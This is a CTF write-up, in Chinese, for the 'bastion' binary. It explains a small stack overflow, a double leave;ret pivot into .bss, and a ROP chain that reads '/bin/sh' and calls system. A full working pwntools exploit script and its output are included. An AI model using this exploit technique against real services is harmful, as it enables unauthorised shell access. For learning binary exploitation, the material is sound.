# bastion 题解

这题是 ROP，但链子没地方放，得先把栈搬走。

## 附件

```
$ checksec --file=bastion
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

No PIE + No canary，NX 开着，另外是 Full RELRO——GOT 只读，改 GOT 这条路直接没了，只能写 ROP。

这题没 strip，`run_command`、`copy_to_stack`、`dispatch` 这些函数名都在。

跑一下：

```
10.0.3.17  (last login: 2015-08-21)
白名单命令: whoami, ls

$
```

输 `whoami` 真能执行，输 `cat /flag` 就回一句 `bash: 命令不在白名单内`。

![checksec](images/01-checksec.png)

*图 1：Full RELRO*

## run_command 里有个 0x30

`run_command` 自己的栈帧很小，逻辑拆成了一串小函数：

```
$ objdump -d --no-show-raw-insn bastion | sed -n '/<run_command>:/,/^$/p'
4014d3: sub    $0x20,%rsp
4014db: call   4011cb <print_prompt>
4014e0: call   4011e6 <read_command>
4014e5: lea    -0x20(%rbp),%rax
4014ec: call   4014a9 <copy_to_stack>
4014f1: call   401205 <save_log>
40150c: call   401453 <dispatch>
401512: leave
401513: ret

$ objdump -d --no-show-raw-insn bastion | sed -n '/<copy_to_stack>:/,/^$/p'
4014a9: push   %rbp
4014b9: mov    $0x30,%edx
4014be: lea    0x3b7b(%rip),%rcx        # 405040 <cmd>
4014cb: call   401080 <memcpy@plt>
```

`buf` 在 `run_command` 的 `rbp-0x20`，只有 `0x20` 字节，`copy_to_stack` 却拷 `0x30`：

```
buf[0x20] | saved rbp | saved ret
0x00~0x20 | 0x20~0x28 | 0x28~0x30
```

刚好覆盖到返回地址为止，多一个字节都没有。也就是说栈上最多只能塞一个 `ret`，长链想都别想——后面的内容还留在 `cmd` 里，根本没上栈。

## 两次 leave

`leave` 就是：

```
mov rsp, rbp
pop rbp
```

`run_command` 的尾声是 `leave; ret`，saved rbp 和 saved ret 都在我们手里。把这两个槽填成：

```
saved rbp = cmd + 0x28
saved ret = leave; ret
```

然后：

| 步骤 | 做了什么 | rsp |
|---|---|---|
| 第一次 `leave` | `rsp = rbp`，`pop rbp` 拿到 `cmd+0x28` | `&saved_ret` |
| `ret` | 跳到 `leave; ret` | `&saved_ret+8` |
| 第二次 `leave` | `rsp = cmd+0x28`，`pop rbp` 吃掉那个 `leave; ret` | `cmd+0x30` |
| 第二次 `ret` | 跳到 `[cmd+0x30]` | `cmd+0x38` |

第二次 `leave` 的 `mov rsp, rbp` 把栈从 `0x7fff...` 搬到了 `.bss` 的 `cmd+0x28`，后面整条链都在 `cmd` 里就地执行。

gdb 里断在 `leave`（`b *0x401512`）单步一遍：

```
before leave  rbp=0x7fffffffe5f0 rsp=0x7fffffffe5d0
0x7fffffffe5f0: 0x0000000000405068  0x0000000000401512
after  leave  rbp=0x405068 rsp=0x7fffffffe5f8
after  ret    rip=0x401512 rsp=0x7fffffffe600
after  leave2 rbp=0x401512 rsp=0x405070
after  ret2   rip=0x401186 rsp=0x405078
```

`0x405068` 是 `cmd+0x28`，`0x405070` 是 `cmd+0x30`，`0x401186` 是第一个 gadget。

![pivot](images/02-pivot.png)

*图 2：两次 leave，rsp 从栈跳到 0x405070*

## 地址

```
$ ROPgadget --binary bastion | grep -E 'pop rdi|pop rsi|pop rdx|leave'
0x0000000000401512 : leave ; ret
0x0000000000401186 : pop rdi ; ret
0x0000000000401192 : pop rdx ; ret
0x000000000040118b : pop rsi ; pop r15 ; ret
```

这题没 strip，`nm bastion | grep cmd` 直接就能看到：

```
0000000000405040 B cmd
```

就算 strip 了，也能从 `copy_to_stack` 里那句 `lea ... # 405040 <cmd>` 反推出来，和 `memcpy` 的源地址对得上。

`system@plt = 0x401050`，`read@plt = 0x401070`。程序里没有 `/bin/sh`
（`strings bastion | grep /bin/sh` 是空的），还得用 `read` 写一个进去。
写到 `cmd+0x90`：链只用到 `cmd+0x88`，后面这截空着，而且肯定可写。

![gadget](images/03-gadget.png)

*图 3：gadget 和 leave; ret*

## 链

```
0x00-0x20  b'A' * 0x20
0x20-0x28  p64(cmd + 0x28)        saved rbp
0x28-0x30  p64(leave_ret)         saved ret
0x30-0x38  pop rdi ; ret
0x38-0x40  0
0x40-0x48  pop rsi ; pop r15 ; ret
0x48-0x50  cmd + 0x90
0x50-0x58  0
0x58-0x60  pop rdx ; ret
0x60-0x68  0x10
0x68-0x70  read@plt               read(0, cmd+0x90, 0x10)
0x70-0x78  pop rdi ; ret
0x78-0x80  cmd + 0x90
0x80-0x88  system@plt             system(cmd+0x90)
```

从 `cmd+0x30` 到 `system` 一共 10 个 qword（0x50 字节），`system` 入口时
`rsp = cmd+0x88`。`cmd` 是 16 字节对齐的，`0x...88 % 16 == 8`，正好符合 ABI，
不用额外垫 `ret`。

## 为什么 cmd 前面有 4KB

`cmd` 在 `0x405040`，它前面 `0x404040`~`0x405040` 是一块 4KB 的日志缓冲。这块不是随便留的：
迁移之后 `rsp` 落在 `.bss`，`system` 自己的栈帧要往 `rsp` 下面长（`do_system` 大概 0x3e8），
下面如果只有几十字节的可写页，一进去就 SIGSEGV。

链接还加了 `-Wl,-z,now`，所有 PLT 在启动时就绑好，省得懒绑定在 `rsp` 下面再划一块 xsave 区。
这也是 checksec 显示 Full RELRO 的原因，不影响利用。

## 交互

两次 `read`：一次读 payload，一次是链里的 `read(0, cmd+0x90, 0x10)` 读 `/bin/sh`。

```python
io.send(payload)           # 不带换行
sleep(0.3)
io.send(b"/bin/sh\x00")    # 手动补 \x00
sleep(0.3)
io.sendline(b"cat /flag")
```

`/bin/sh` 后面的 `\x00` 必须自己加，链里的 `read` 不会帮你补。

## exp

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BIN = './bastion'
elf = ELF(BIN, checksec=False)

CMD = 0x405040
SCRATCH = CMD + 0x90
POP_RDI = 0x401186
POP_RSI_R15 = 0x40118B
POP_RDX = 0x401192
LEAVE = 0x401512
SYSTEM = elf.plt['system']
READ = elf.plt['read']


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)


io = start()
io.recvuntil(b"$ ")

payload = b'A' * 0x20
payload += p64(CMD + 0x28)
payload += p64(LEAVE)
payload += p64(POP_RDI) + p64(0)
payload += p64(POP_RSI_R15) + p64(SCRATCH) + p64(0)
payload += p64(POP_RDX) + p64(0x10)
payload += p64(READ)
payload += p64(POP_RDI) + p64(SCRATCH)
payload += p64(SYSTEM)

io.send(payload)
sleep(0.3)
io.send(b"/bin/sh\x00")
sleep(0.3)
io.sendline(b"cat /flag")
print(io.recvall(timeout=3).decode(errors="replace"), end="")
```

## 跑一下

```
$ python3 solve.py
...
bash: 命令不在白名单内
# TODO: 白名单该更新了 —— 运维老张
flag{local_test_flag}
```

「命令不在白名单内」是正常的：payload 不是 `whoami` 也不是 `ls`，`strncmp` 失败，
打印完这句函数返回，迁移才接手。

![getshell](images/04-getshell.png)

*图 4：迁到 cmd 之后拿到 shell*
